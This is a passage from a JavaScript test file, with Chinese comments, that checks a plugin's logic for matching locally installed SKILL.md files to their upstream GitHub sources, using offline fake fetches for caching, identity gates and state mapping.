  ok('缓存重验：update.js 真的 import 了这个函数',
    /similarity, cachedSourceIsStale \} from '\.\/skill-source\.js'/.test(upd))

  // ── BOM：同一份输入不能给出两个答案 ──
  //
  // `normalizeSkillBody` 首行就去 BOM，`repoFromFrontmatter` 原本没有 →
  // 带 BOM 的 SKILL.md 正文能比对、但 frontmatter 里的仓库定不到。
  // 本机 292 个 SKILL.md 里 3 个带 BOM（syslab-* 一族），恰好都没写
  // `repository:`，所以缺陷尚未在任何结论上露头 —— 正因如此更不能不管。
  const fmPlain = '---\nname: x\nrepository: github.com/a/b\n---\n\nbody'
  const fmBom = '\uFEFF' + fmPlain
  ok('BOM：无 BOM 时 frontmatter 能读出仓库', repoFromFrontmatter(fmPlain) === 'a/b')
  ok('BOM：带 BOM 时也必须读出同一个仓库', repoFromFrontmatter(fmBom) === 'a/b')
  ok('BOM：两路给同一个答案', repoFromFrontmatter(fmBom) === repoFromFrontmatter(fmPlain))
  ok('BOM：没有 frontmatter 仍返回 null', repoFromFrontmatter('just text') === null)
  ok('BOM：空输入不抛', repoFromFrontmatter('') === null && repoFromFrontmatter(null) === null)
}

/* 状态映射档：upstream 的四种结论不许互相塌陷。
 *
 * 历史（两次，同一类错，只修了一半）：
 *   · 2026-12-11 这里无条件写 `local-only`，20 条 market 来源被显示成「本地自有」。
 *   · 修完之后写成 `marketVerdict ? 'market' : 'local-only'` —— 把 `unknown`
 *     继续塌成 `local-only`。2026-12-15 实测 543 条 skillsrc 里 93 条是
 *     `verdict: 'unknown'`（理由全部是「GitHub 上没有同名 SKILL.md」，不是限流、
 *     不是网络、不是正文过短），这 93 条在面板上全显示为「本地自有」。
 *     `client.js` 的 STATE_LABEL 有 `'unknown': '无法判定'`，skill 行从未用过它。
 *
 * 三个事实强度：local-only = 查了，没有；unknown = 查了，不知道有没有；
 * market = 市场登记过但拼不出坐标。把 unknown 说成 local-only 是把未知当否定。
 */
{
  const upd = readFileSync(new URL('../plugins/dsh-auto-update/lib/update.js', import.meta.url), 'utf8')
  const flat = upd.replace(/\r\n/g, '\n')

  // 行为判据：把真实表达式抽出来跑，而不是指望读源码正则。
  const m = /const srcState = ([\s\S]*?)\n\s*return out\(srcState/.exec(flat)
  ok('状态映射：表达式可被定位（否则下面几条都是空跑）', Boolean(m))

  let map = null
  if (m) {
    const expr = m[1].trim().replace(/\s*\n\s*/g, ' ')
    const body = /^const srcState = (.*)$/.exec(expr) ? RegExp.$1 : expr
    // 只接受形如 `A ? x : A2 ? y : z` 的纯表达式，避免把任意代码 eval 进来。
    if (/^src\.verdict === '[a-z-]+' \? '[a-z-]+'(\s*:\s*src\.verdict === '[a-z-]+' \? '[a-z-]+')?\s*:\s*'[a-z-]+'$/.test(body.trim())) {
      map = new Function('src', `return (${body})`)
    }
    ok('状态映射：形态是纯三元链（可安全求值）', typeof map === 'function')
  }

  if (map) {
    const cases = [
      [{ verdict: 'market' }, 'market'],
      [{ verdict: 'unknown' }, 'unknown'],
      [{ verdict: 'local' }, 'local-only'],
      [{}, 'local-only'],
      [{ verdict: 'found' }, 'local-only'],
      [{ verdict: undefined }, 'local-only'],
    ]
    for (const [input, want] of cases) {
      const got = map(input)
      ok(`状态映射：${String(input.verdict)} -> ${want}`, got === want, `got=${got}`)
    }
  }

  // 静态闸：旧塌陷式不许回来。
  ok('状态映射：unknown 塌成 local-only 的旧表达式已消失',
    !/marketVerdict \? 'market' : 'local-only'/.test(flat))
  ok('状态映射：unknown 分支在源码里', /src\.verdict === 'unknown' \? 'unknown'/.test(flat))
  // 正文可读 与 contentUnreadable 是互斥的两个事实。
  //
  // 实测 2026-12-15：`sourceInfo.contentUnreadable = true` 写在了
  // `if (body !== null) { ... }` 块**闭合之后**，于是每一行都会打上这个标记 ——
  // 包括正文明明读到了、`contentFingerprint` 都算完了的那 57 行。面板上同时出现
  // 「上游 SKILL.md 取不到，正文比对没做成」和由那段正文算出的 similarity，
  // 同一行两个互相否定的事实。
  //
  // 判据分两层：静态层证明那行在 else 里；行为层证明两条路真的互斥。
  ok('正文标记：contentUnreadable 位于 body 为 null 的分支',
    /\}\s*else\s*\{\s*\n\s*sourceInfo\.contentUnreadable = true/.test(flat.replace(/\r\n/g, '\n')))
  // 行为层：真跑两条路，证明互斥不是靠读源码猜的。
  //
  // 不能随便挑一条本地 skill 就测：多数条目会先在身份歧义/市场查询那几步返回，
  // 根本到不了「取正文」。所以**直接把一条 found 记录注入缓存**
  // （`skillsrc:v2:<name>` 是 resolveSkillUpstream 的唯一键），再用
  // `deps.fetchCandidateBody` 控制正文读得到 / 读不到。
  {
    const { judge: _judgeFn } = await import('../plugins/dsh-auto-update/lib/update.js')

    const NAME = 'gate-body-probe'
    const PATH_OK = 'skills/gate-body-probe/SKILL.md'
    const entry = {
      name: NAME, kind: 'skill', dir: tmpdir(), md: '# local body\n' + 'y'.repeat(2000),
      slug: null, version: null, mdPath: PATH_OK,
    }
    // 缓存键里的 schema 版本**从源码派生**，不得写死。
    // 教训（2026-12-16）：把 `SKILL_SRC_SCHEMA` 从 2 提到 3 之后，这里写死的
    // `skillsrc:v2:` 不再命中，两条断言当场变红 —— 那其实证明**版本提升生效了**，
    // 但红的是门禁自己。写死一个本该跟源码同步的数字，就是把判据变成和维护动作
    // 对抗的东西；派生它，断言就只盯行为。
    const _uSrc = readFileSync(new URL('../plugins/dsh-auto-update/lib/update.js', import.meta.url), 'utf8')
    const _schema = Number(/const SKILL_SRC_SCHEMA = (\d+)/.exec(_uSrc)?.[1])
    ok('正文标记：门禁派生到 schema 版本', Number.isInteger(_schema) && _schema >= 3, `schema=${_schema}`)
    const freshCache = () => ({
      version: 1,
      entries: {
        [`skillsrc:v${_schema}:${NAME}`]: {
          at: Date.now(), schema: _schema, name: NAME, verdict: 'found',
          repo: 'gate-org/gate-repo', path: PATH_OK,
          url: `https://github.com/gate-org/gate-repo/blob/HEAD/${PATH_OK}`,
          reason: 'gate 注入的阳性来源（不联网）',
        },
      },
    })
    // `force` 必须是 false：`resolveSkillUpstream` 在 force 时**整段跳过缓存**
    // （update.js 的 `if (!force && hit?.at)`），注入的记录就永远读不到，两条路
    // 会一样地走真实网络、一样地拿不到正文 —— 判据于是变成恒真。
    // 缓存里的 `at` 设成 now，`cachedSourceIsStale` 也过（basename 是 SKILL.md）。
    const mk = (bodyFn) => ({
      overrides: {}, cache: freshCache(), ttlMs: 6 * 3600 * 1000, force: false,
      profile: 'desktop', sourceBudget: { used: 0, max: 80 }, webSearch: null,
      deps: { fetchCandidateBody: bodyFn },
    })

    // 阳：正文读得到 → 必须产出指纹，且**不得**标 contentUnreadable
    const readable = await _judgeFn(entry, mk(async () => '# upstream body\n' + 'x'.repeat(2000)))
    const a = { fp: Boolean(readable.contentFingerprint), un: readable.source?.contentUnreadable === true }
    ok('正文标记：读到正文 → 有指纹且不标 unreadable',
      a.fp === true && a.un === false, JSON.stringify(a))

    // 阴：正文读不到 → 必须标 contentUnreadable，且不得有指纹
    const unreadable = await _judgeFn(entry, mk(async () => null))
    const b = { fp: Boolean(unreadable.contentFingerprint), un: unreadable.source?.contentUnreadable === true }
    ok('正文标记：读不到正文 → 标 unreadable 且无指纹',
      b.un === true && b.fp === false, JSON.stringify(b))

    // 互斥：任何一条路径都不许同时成立
    ok('正文标记：两条路不得同时成立（互斥）',
      !(a.fp && a.un) && !(b.fp && b.un), JSON.stringify({ a, b }))
  }


  // 已下架 ≠ 自写。
  //
  // 实测 2026-12-15：skill-creator-king 的 sidecar 带 slug，但 SkillHub 已无该条目，
  // 于是走 update.js 的 `hub.error === 'not-found'` 分支。那一行原本写 `local-only`，
  // 而它自己的 note 却说「来源可能已下架」—— 同一行里两个互相矛盾的陈述：
  //   · local-only = 「本机根本没找到任何上游」→ 用户会以为是自己写的；
  //   · 事实是「它明明是市场装的，只是现在下架了」= market（有登记、无坐标）。
  ok("状态映射：已下架走 market 而不是 local-only",
    /hub\.error === 'not-found'[\s\S]{0,700}?return out\('market'/.test(flat))
  ok("状态映射：已下架分支不再写 local-only",
    !/已无此条目[\s\S]{0,120}?'local-only'/.test(flat))

  // 与 client 的标签表对齐：unknown 必须真的有 UI 标签，否则改了映射用户也看不出来。
  const cli = readFileSync(new URL('../plugins/dsh-auto-update/client.js', import.meta.url), 'utf8')
  ok("状态映射：client.js 有 'unknown' 的标签", /'unknown':\s*'/.test(cli))
}

/* 集合仓库定源档（lib/collection-repos.js）。
 *
 * 这一档的判据全部离线：注入 `fetchImpl` / `sleep`，不碰网络。
 *
 * 为什么值得单开一节：它是唯一一档能以 **15 次请求换 41 条定源** 的通道
 * （2026-12-14 真网络实测：41/103 直接命中，暖机 34.1 s），
 * 但它也同时握有三个能把自己变成灾难的杠杆：
 *   ① 按仓库取树 → 不缓存就是「346 条 × 15 仓」；
 *   ② 失败不缓存 → 一次网络抖动变成 15 × 45 s × 346；
 *   ③ 把「没查成」写成「没有」→ 整档结论全假。
 * 所以下面每条断言都盯着其中一个杠杆，而不是盯着「函数能跑」。 */
{
  const C = await import('../plugins/dsh-auto-update/lib/collection-repos.js')
  const { matchSkillDirs, pathsFromTree, warmTrees, findInCollectionRepos, beginRound, clearTreeCache, peekTree } = C

  // ── matchSkillDirs：判据是「父目录名」，不是「整条路径含这个名字」──
  const tree = [
    'skills/foo/SKILL.md', // 正本布局
    'Skills/api/foo/SKILL.md', // 分类子目录
    'foo/SKILL.md', // 平铺
    'skills/bar/skill.md', // 小写文件名
    'references/imagegen-SKILL.md', // 负例：参考文档
    'docs/foo/SKILL.md.bak', // 负例：备份
    'skills/foo/README.md', // 负例：同目录但不是 SKILL.md
    'other/thing/SKILL.md', // 负例：名字不在 wanted 里
    'skills/foo', // 负例：tree 条目（无文件名）
  ]
  const m = matchSkillDirs(tree, new Set(['foo', 'bar', 'imagegen']))
  ok('集合仓：父目录名命中（正本布局）', (m.get('foo') || []).includes('skills/foo/SKILL.md'))
  ok('集合仓：父目录名命中（分类子目录）', (m.get('foo') || []).includes('Skills/api/foo/SKILL.md'))
  ok('集合仓：父目录名命中（平铺）', (m.get('foo') || []).includes('foo/SKILL.md'))
  ok('集合仓：文件名大小写不敏感', (m.get('bar') || []).includes('skills/bar/skill.md'))
  ok('集合仓：`imagegen-SKILL.md` 不算 imagegen（与结构闸同一条判据）', m.get('imagegen') === undefined)
  ok('集合仓：`SKILL.md.bak` 不算', !JSON.stringify([...m.values()].flat()).includes('.bak'))
  ok('集合仓：SIBLING README 不算', !JSON.stringify([...m.values()].flat()).includes('README.md'))
  ok('集合仓：名字不在 wanted 里不产出', m.get('thing') === undefined)
  // 同名多处命中时只留前 4 条：这是上限，不是「找齐」。写成「留全部」会让
  // 一个镜像仓（同一 skill 3 份）把 pickByContent 的下载预算全吃掉。
  const many = Array.from({ length: 9 }, (_, i) => `m${i}/foo/SKILL.md`)
  ok('集合仓：同名最多留 4 条（不吃比对的下载预算）', (matchSkillDirs(many, ['foo']).get('foo') || []).length === 4)
  ok('集合仓：空输入不抛', matchSkillDirs([], ['foo']).size === 0 && matchSkillDirs(null, []).size === 0)

  // ── pathsFromTree：truncated 必须原样交出 ──
  const pt = pathsFromTree({ tree: [{ path: 'a/b', type: 'blob' }, { path: 'c/d', type: 'tree' }, { path: 'e/f' }], truncated: true })
  ok('集合仓：pathsFromTree 只收 blob', !pt.paths.includes('c/d'))
  ok('集合仓：pathsFromTree 收无 type 的条目（GitHub 有这种）', pt.paths.includes('e/f'))
  ok('集合仓：pathsFromTree 把 truncated 原样交出', pt.truncated === true)
  ok('集合仓：pathsFromTree 缺 truncated 时为 false', pathsFromTree({ tree: [] }).truncated === false)

  // ── warmTrees：失败也入缓存 + 同一轮只跑一次 ──
  clearTreeCache()
  let calls = 0
  const boom = async () => { calls++; throw new Error('net-down') }
  const w1 = await warmTrees({ repos: ['a/b'], fetchImpl: boom, sleep: async () => {} })
  ok('集合仓：暖机失败计数正确', w1.ok === 0 && w1.failed === 1, JSON.stringify(w1))
  ok('集合仓：暖机失败也写缓存（这一轮不再重试）', peekTree('a/b')?.error === 'net-down')
  calls = 0
  await warmTrees({ repos: ['a/b'], fetchImpl: boom, sleep: async () => {} })
  ok('集合仓：同一轮内不重试失败的仓库', calls === 0, `calls=${calls}`)
  clearTreeCache()

  // 成功路径：一次网络 → 后续零请求（这是整档存在的经济学前提）
  clearTreeCache()
  calls = 0
  const goodTree = async () => ({ ok: true, status: 200, json: async () => ({ tree: [{ path: 'skills/foo/SKILL.md', type: 'blob' }], truncated: false }) })
  await warmTrees({ repos: ['a/b'], fetchImpl: goodTree, sleep: async () => {} })
  calls = 0
  const t2 = await findInCollectionRepos({ names: ['foo'], repos: ['a/b'], fetchImpl: goodTree, sleep: async () => {} })
  ok('集合仓：暖机之后查表零请求', calls === 0, `calls=${calls}`)
  ok('集合仓：查表命中给出 repo/path/url 三元组',
    (t2.get('foo') || [])[0]?.repo === 'a/b'
    && (t2.get('foo') || [])[0]?.path === 'skills/foo/SKILL.md'
    && String((t2.get('foo') || [])[0]?.url).includes('/blob/HEAD/'))

  // ── 截断的树：算「没查成」，不能算「没有」──
  clearTreeCache()
  const truncTree = async () => ({ ok: true, status: 200, json: async () => ({ tree: [{ path: 'skills/foo/SKILL.md', type: 'blob' }], truncated: true }) })
  const t3 = await findInCollectionRepos({ names: ['foo', 'bar'], repos: ['a/b'], fetchImpl: truncTree, sleep: async () => {} })
  ok('集合仓：截断的树仍用已看到的路径', (t3.get('foo') || []).length === 1)
  ok('集合仓：截断的树记进 failed（不是「没有」）', Array.isArray(t3.failed) && t3.failed.some((f) => f.truncated === true))
  ok('集合仓：failed 不可枚举（不影响 Map 键遍历）', Object.keys(t3).length === 0)

  // ── HTTP 非 200：带 status 记进 failed ──
  clearTreeCache()
  const notFound = async () => ({ ok: false, status: 404, json: async () => ({}) })
  const t4 = await findInCollectionRepos({ names: ['foo'], repos: ['a/b'], fetchImpl: notFound, sleep: async () => {} })
  ok('集合仓：404 记进 failed 且带 status', t4.failed?.[0]?.status === 404 && t4.size === 0)

  // ── beginRound：新一轮才重试失败项 ──
  clearTreeCache()
  calls = 0
  await warmTrees({ repos: ['a/b'], fetchImpl: boom, sleep: async () => {} })
  beginRound()
  calls = 0
  await warmTrees({ repos: ['a/b'], fetchImpl: boom, sleep: async () => {} })
  ok('集合仓：beginRound 之后才重试失败项', calls === 1, `calls=${calls}`)

  // ── 预算：deadline 已过就不开新仓库 ──
  clearTreeCache()
  calls = 0
  const w2 = await warmTrees({ repos: ['a/b', 'c/d'], fetchImpl: goodTree, sleep: async () => {}, deadline: Date.now() - 1 })
  ok('集合仓：预算用完就不开新仓库', calls === 0 && w2.skipped === 2, `calls=${calls} ${JSON.stringify(w2)}`)

  // ── offline：绝不发请求 ──
  clearTreeCache()
  calls = 0
  const w3 = await warmTrees({ repos: ['a/b'], fetchImpl: goodTree, sleep: async () => {}, offline: true })
  ok('集合仓：offline 不发任何请求', calls === 0 && w3.offline === true)
  clearTreeCache()

  // ── 接线：skill-source.js 里这一档排在第 2.2 位，且与其余档位同一条纪律 ──
  const ss = readFileSync(new URL('../plugins/dsh-auto-update/lib/skill-source.js', import.meta.url), 'utf8')
  ok('集合仓：接进 resolveSkillSource 且在 skills.sh 之前',
    /collectionRepos !== false[\s\S]{0,3000}?if \(opts\.skillsSh !== false\)/.test(ss))
  ok('集合仓：`opts.collectionRepos === false` 可关闭这一档', ss.includes('opts.collectionRepos !== false'))
  ok('集合仓：命中时 registry 标为 collection-repo', ss.includes("registry: 'collection-repo'"))
  // 2026-12-16：这一档原来是一条四层三元链（no-match / identity-mismatch /
  // unreachable / all-gone + 兜底），各分支措辞不一致，正是「最高 undefined」
  // 泄漏的来源。现在统一走 `describeRejection()`。断言改为盯**新接线**：
  // 集合仓那一条 note 必须用它，且旧的三元链不得回来。
  ok('集合仓：多种 verdict 统一走 describeRejection（不回到三元链）',
    /_collectionNote = `[^`]*\$\{describeRejection\(picked\)\}/.test(ss)
    && !/picked\.verdict === 'no-match'[\s\S]{0,300}?picked\.verdict === 'all-gone'/.test(ss))
  ok('集合仓：没查成的仓库数进 note（不写成「没有」）', ss.includes('没查成，不能算「没有」'))
  ok('集合仓：旁证挂进失败 reason（wbNote 合并）', /_collectionNote \? `；集合仓库那一路/.test(ss))
  ok('集合仓：_collectionNote 每轮清理（不跨 skill 泄漏）', ss.includes('delete opts._collectionNote'))
  ok('集合仓：deadline 传下去（不越单行预算）', /findInCollectionRepos\(\{[\s\S]{0,400}?deadline: Number\(opts\.deadline\)/.test(ss))

  // ── audit() 里暖机一次，且结果进 payload 而不是打日志 ──
  const upd = readFileSync(new URL('../plugins/dsh-auto-update/lib/update.js', import.meta.url), 'utf8')
  ok('集合仓：audit() 在 worker 之前暖机一次', /beginRound\(\)[\s\S]{0,600}?warmTrees\(/.test(upd))
  ok('集合仓：暖机结果进 payload（本文件无 logger）', upd.includes('collectionReposWarmed: collectionWarm'))
  ok('集合仓：暖机失败不拖垮审计（catch 成 error 字段）', /collectionWarm = \{ ok: 0, failed: 0, skipped: 0, error:/.test(upd))
  ok('集合仓：warmTrees 独立预算（不共用行预算）', /const WARM_BUDGET_MS = 50_000/.test(upd))
}

/* ── 身份闸：上游写的 name 不是这个 skill 时不得被钉住 ──────────────────
 *
 * 缺陷形态（2026-12-15 实测定的判据）：集合仓库里同名目录很多，
 * `offensive-windows-mitigations` 在 6 个 Claude-Red 仓库里各有一份，
 * 最高分 **0.548**，离 `CONTENT_MATCH_MIN = 0.55` 只差 **0.002**。
 * 一旦越过，面板会显示「有上游」并允许点更新 —— 把**别人**的正文写进本地。
 *
 * 闸门方向是反向的：**两边都写了 `name:` 且不同 → 拒绝**。
 * 不能要求「必须有 name」，因为 `Dark-Night0/Claude-Red` 下 **26 份**
 * SKILL.md 本体没有 frontmatter，而它们是合法来源（实测 26/26）。
 *
 * 下面每一臂都跑真实 `pickByContent`（注入假 fetchImpl 控制上游正文），
 * 不是读源码猜行为 —— 第 1 臂是**关键正例**：正文与本地逐字相同
 * （相似度理应为 1.0）时仍需拒绝，证明身份优先于分数。 */
{
  const S = await import('../plugins/dsh-auto-update/lib/skill-source.js')
  const { pickByContent, upstreamSkillName } = S

  const localBody = `---
name: audit-loop
description: Router for a five-stage audit loop.
---

# audit-loop

## When to use

Use this skill when asked to audit a code, a repository, a project, or an
optimization review. It routes to baseline-audit, architecture-analysis,
refactor-planning, incremental-refactor and change-verification.

## How it works

Start at Stage 1 unless a current .audit artifact says otherwise. Loads one
stage skill at a time and resumes from the artifacts on disk.
`
  const bodyOtherName = localBody.replace('name: audit-loop', 'name: offensive-windows-boundaries')
  const bodyNoFrontmatter = localBody.split('\n').filter((l) => !/^(---|name:|description:)/.test(l)).join('\n')

  const fakeFetch = (map) => async (url) => {
    const p = url.replace(/^.*?\/HEAD\//, '')
    const body = map[p]
    if (body === undefined) return { status: 404, ok: false, arrayBuffer: async () => new ArrayBuffer(0) }
    const buf = Buffer.from(body, 'utf8')
    return {
      status: 200,
      ok: true,
      arrayBuffer: async () => buf.buffer.slice(buf.byteOffset, buf.byteOffset + buf.byteLength),
    }
  }
  const one = (p) => [{ repo: 'someone/collection', path: p, url: `https://github.com/someone/collection/blob/HEAD/${p}` }]
  const run = (body, opts = {}) => pickByContent(one('skills/audit-loop/SKILL.md'), localBody, {
    ...opts, fetchImpl: fakeFetch({ 'skills/audit-loop/SKILL.md': body }),
  })

  // 阳性：上游 name 不同 → 必须 identity-mismatch，且理由里带得上游名字
  const r1 = await run(bodyOtherName)
  ok('身份闸：上游 name 不同 → identity-mismatch', r1?.verdict === 'identity-mismatch', `verdict=${r1?.verdict}`)
  ok('身份闸：拒绝时记下上游写的 name（供面板说明）',
    r1?.identityRejected?.[0]?.upstreamName === 'offensive-windows-boundaries',
    JSON.stringify(r1?.identityRejected?.[0] ?? null))

  // 阴性对照 1：上游 name 相同 → 必须 picked（闸不误杀）
  const r2 = await run(localBody)
  ok('身份闸：上游 name 相同 → picked（不误杀）', r2?.verdict === 'picked', `verdict=${r2?.verdict}`)
  ok('身份闸：命中时 similarity 接近 1', (r2?.score ?? 0) > 0.95, `score=${r2?.score}`)

  // 阴性对照 2：上游没有 frontmatter → 必须 picked。
  // 这一臂专门盯「必须有 name 才算」那个错误实现（它会误杀 26 条 Claude-Red）。
  const r3 = await run(bodyNoFrontmatter)
  ok('身份闸：上游无 frontmatter → picked（Claude-Red 那 26 条不能被误杀）',
    r3?.verdict === 'picked', `verdict=${r3?.verdict} score=${r3?.score}`)

  // 阴性对照 3：opts.localName 与上游相符时也要放行（目录名与 frontmatter 名可能不同）
  const r4 = await run(localBody, { localName: 'audit-loop' })
  ok('身份闸：opts.localName 相符 → picked', r4?.verdict === 'picked', `verdict=${r4?.verdict}`)
  const r5 = await run(localBody, { localName: 'some-other-dir-name' })
  ok('身份闸：仅与 frontmatter 名相符也放行（取并集，不要求两者相等）',
    r5?.verdict === 'picked', `verdict=${r5?.verdict}`)

  // upstreamSkillName 的边界（空/缺/引号/无 name）
  ok('upstreamSkillName: 普通写法', upstreamSkillName('---\nname: x\n---\nb\n') === 'x')
  ok('upstreamSkillName: 引号写法', upstreamSkillName('---\nname: "x"\n---\nb\n') === 'x')
  ok('upstreamSkillName: 没 frontmatter → null', upstreamSkillName('# t\nbody\n') === null)
  ok('upstreamSkillName: frontmatter 没 name → null', upstreamSkillName('---\nversion: 1\n---\nb\n') === null)
  ok('upstreamSkillName: 空 name → null', upstreamSkillName('---\nname:   \n---\nb\n') === null)
  ok('upstreamSkillName: undefined 不抛', upstreamSkillName(undefined) === null)

  // 静态接线：闸必须排在 sort 之前（先剔再排，否则同分候选的排序会被已剔项影响），
  // 且每个 scored.push 都要带 upstreamName，否则闸永远看不到上游名字。
  // 计数用**行级**判据而不是 `\{[^}]*\}` 那种正则 —— 对象里的 `bytes: got.body.length`
  // 没有 `}`，但 `{ candidate: c, ... }` 这种写法让跨行正则极易失配（第一次就踩了）。
  const ssrc = readFileSync(new URL('../plugins/dsh-auto-update/lib/skill-source.js', import.meta.url), 'utf8')
  const pushLines = ssrc.split('\n').filter((l) => /scored\.push\(/.test(l))
    // `scored.push(...kept)` 是身份闸把幸存项放回去，不是「从上游正文造一条」，
    // 它当然没有 upstreamName —— 不算漏改。只盯造对象的那几处。
    .filter((l) => !/scored\.push\(\.\.\./.test(l))
  ok('身份闸：每个 scored.push 都带 upstreamName',
    pushLines.length >= 2 && pushLines.every((l) => /upstreamName: upstreamSkillName\(/.test(l)),
    `pushes=${pushLines.length} ok=${pushLines.filter((l) => /upstreamName:/.test(l)).length}`)
  // 位置比较比窗口正则准：不回退到固定字符窗口，便不会因为插入一段注释就失配。
  // 2026-12-16 就是这样变红的：在身份闸与 sort 之间插了路径名闸（约 20 行），
  // 400 字符的 `[\s\S]{0,400}?` 窗口装不下 —— 而那恰好是**功能正常**的状态。
  // 判据应该盯「先后顺序」，不该盯「之间隔了多少字」。
  const iIdent = ssrc.search(/identityRejected\.push\(/)
  const iPathGate = ssrc.search(/pathRejected\.push\(/)
  const iSort = ssrc.search(/scored\.sort\(\(a, b\)/)
  ok('身份闸：剔除发生在 sort 之前',
    iIdent > 0 && iSort > 0 && iIdent < iSort,
    `identity@${iIdent} sort@${iSort}`)
  ok('路径名闸：剔除也发生在 sort 之前',
    iPathGate > 0 && iSort > 0 && iPathGate < iSort,
    `path@${iPathGate} sort@${iSort}`)

  // ── 路径名闸：行为级判据 ──────────────────────────────────────────────
  // 上面两条只是**静态接线**（闸排在哪里）。这里补行为层：判据真的能拦住
  // 2026-12-16 标定出的 5 条真实误配，且不误杀真命中。
  //
  // 全部路径取自 `~/.dsh/auto-update/upstream-cache.json` 的真实行，
  // 不是我编的 —— 第一版我就编了一条 `implicits -> implicit-cad`，
  // 实际缓存里是 `implicits -> skills/implicits/SKILL.md`，用例本身就是错的。
  {
    const { skillPathStem, pathNameAgrees, PATH_NAME_TRUST_SCORE } = S

    // 9 条真值表：前 5 条是标定出的真实误配（零共同词），后 4 条是真命中。
    const truth = [
      ['jeb-headless-mcp-boot', 'skills/minecraft-jev/SKILL.md', false],
      ['marvis-upstream-model-routing-verification', 'work-item-router/SKILL.md', false],
      ['native-addon-source-rebuild-hotswap', 'plugins/dev-workflow/skills/nodejs-core/SKILL.md', false],
      ['gcode', 'skills/print3d/SKILL.md', false],
      ['sdf', 'skills/implicit-cad/SKILL.md', false],
      ['implicits', 'skills/implicits/SKILL.md', true],
      ['gcode', 'skills/gcode/SKILL.md', true],
      ['triage-validation', 'skills/triage-validation/SKILL.md', true],
      ['offensive-osint-checklist', 'offensive-osint-methodology/SKILL.md', true],
    ]
    for (const [name, path, want] of truth) {
      const got = pathNameAgrees(skillPathStem(path), new Set([name]))
      ok(`路径名闸：${name} <- ${path}`, got === want, `got=${got} want=${want}`)
    }

    // 没有证据不能否决：裸 SKILL.md（无目录名）、空名字集合都放行。
    ok('路径名闸：裸 SKILL.md 不否决', pathNameAgrees(skillPathStem('SKILL.md'), new Set(['x'])) === true)
    ok('路径名闸：空 acceptNames 不否决', pathNameAgrees('minecraft-jev', new Set()) === true)
    ok('路径名闸：门限 > 标定误配上界 0.696', PATH_NAME_TRUST_SCORE > 0.696, `t=${PATH_NAME_TRUST_SCORE}`)
    ok('路径名闸：门限 < 1.0（给改名重发留余地）', PATH_NAME_TRUST_SCORE < 1.0, `t=${PATH_NAME_TRUST_SCORE}`)

    // 行为层：上游**没写** `name:` frontmatter 时，身份闸（`if (up !== null)`）整道
    // 失效 —— 这正是路径名闸覆盖的新场景。用真实误配路径 + 与本地同篇幅的正文。
    // 正文构造是**判据的一部分**，不能随手编：
    //   · 必须 ≥ CONTENT_MATCH_MIN(0.55)，否则连「是不是同一个 skill」都不过，
    //     验不到路径名闸（第一次就踩了：我拼了一段无关正文，真命中臂报 no-match）；
    //   · 又必须 < PATH_NAME_TRUST_SCORE(0.90)，否则「改名重发」例外会放行，
    //     误配臂也拦不住。
    // 做法：拿本地正文**去掉 name: 行**（模拟上游没写 frontmatter），再砍掉尾部
    // 一部分，把相似度压进 (0.55, 0.90)。实测值由下面的断言当场约束。
    const localJeb = localBody.replace('name: audit-loop', 'name: jeb-headless-mcp-boot')
    const localLines = localJeb.split('\n')
    const upNoName = localLines
      .filter((l) => !/^name:/.test(l))
      .slice(0, Math.ceil(localLines.length * 0.7))
      .join('\n')
    const badPath = [{ repo: 'RestartFU/minecraft-mcp', path: 'skills/minecraft-jev/SKILL.md', url: 'u' }]
    const goodPath = [{ repo: 'someone/right', path: 'skills/jeb-headless-mcp-boot/SKILL.md', url: 'u' }]
    const fetchSame = async () => {
      const buf = Buffer.from(upNoName, 'utf8')
      return { ok: true, status: 200, arrayBuffer: async () => buf.buffer.slice(buf.byteOffset, buf.byteOffset + buf.byteLength) }
    }
    const rb = await pickByContent(badPath, localJeb, { localName: 'jeb-headless-mcp-boot', fetchImpl: fetchSame })
    const rg = await pickByContent(goodPath, localJeb, { localName: 'jeb-headless-mcp-boot', fetchImpl: fetchSame })
    const _sim = S.similarity(S.normalizeSkillBody(upNoName), S.normalizeSkillBody(localJeb))
    ok('路径名闸：判据正文的相似度落在 (0.55, 0.90) 才能验到闸',
      _sim > S.CONTENT_MATCH_MIN && _sim < PATH_NAME_TRUST_SCORE, `sim=${_sim.toFixed(3)}`)
    ok('路径名闸：上游无 name 时误配路径被拒', rb?.verdict === 'identity-mismatch', `verdict=${rb?.verdict} score=${rb?.score}`)
    ok('路径名闸：拒绝时记下目录名（供面板说明）',
      rb?.pathRejected?.[0]?.stem === 'minecraft-jev', JSON.stringify(rb?.pathRejected?.[0] ?? null))
    ok('路径名闸：真命中路径不被误杀', rg?.verdict === 'picked', `verdict=${rg?.verdict} score=${rg?.score}`)

    // ── 缓存读侧重验：缓存是结论的搬运工，不是免检通道 ──
    const { cachedSourceIsStale } = S
    const base = { verdict: 'found', repo: 'r/r', path: 'skills/minecraft-jev/SKILL.md', similarity: 0.656 }
    ok('缓存重验：零共同词 + 低相似 → 判过期',
      cachedSourceIsStale({ ...base, name: 'jeb-headless-mcp-boot' }) === true)
    ok('缓存重验：有 name 的真命中仍在 TTL 内生效',
      cachedSourceIsStale({ ...base, name: 'minecraft-jev' }) === false)
    ok('缓存重验：没有 name 字段时不否决（老缓存不得被整批抛弃）',
      cachedSourceIsStale({ ...base }) === false)
    ok('缓存重验：目录名不同但正文几乎逐字相同 → 放行（改名重发）',
      cachedSourceIsStale({ ...base, name: 'jeb-headless-mcp-boot', similarity: 0.95 }) === false)
    ok('缓存重验：相似度缺失时按 0 处理，宁可重查',
      cachedSourceIsStale({ verdict: 'found', name: 'jeb-headless-mcp-boot', path: 'skills/minecraft-jev/SKILL.md' }) === true)
    ok('缓存重验：basename 不是 SKILL.md 仍判过期（老判据保留）',
      cachedSourceIsStale({ verdict: 'found', name: 'x', path: 'docs/x.md', similarity: 1 }) === true)

    // ── 渲染器泄漏自愈：坏文案让缓存自行失效 ──────────────────────────────
    // 那 38 条 `最高 undefined` 是**写侧修好之前**写进缓存的，verdict 本身正确、
    // 错的只是给人看的那句话。若不处理，它们会在 7 天 TTL 内一直显示在面板上。
    ok('自愈：reason 含 undefined 判过期',
      cachedSourceIsStale({ verdict: 'unknown', name: 'x', reason: '最高 undefined < 门限 0.55' }) === true)
    ok('自愈：reason 含 NaN 判过期',
      cachedSourceIsStale({ verdict: 'found', name: 'x', path: 'skills/x/SKILL.md', similarity: 0.9, reason: 'sim=NaN' }) === true)
    ok('自愈：reason 含 [object Object] 判过期',
      cachedSourceIsStale({ verdict: 'unknown', reason: '读到 [object Object]' }) === true)
    ok('自愈：干净 unknown 不因文案过期',
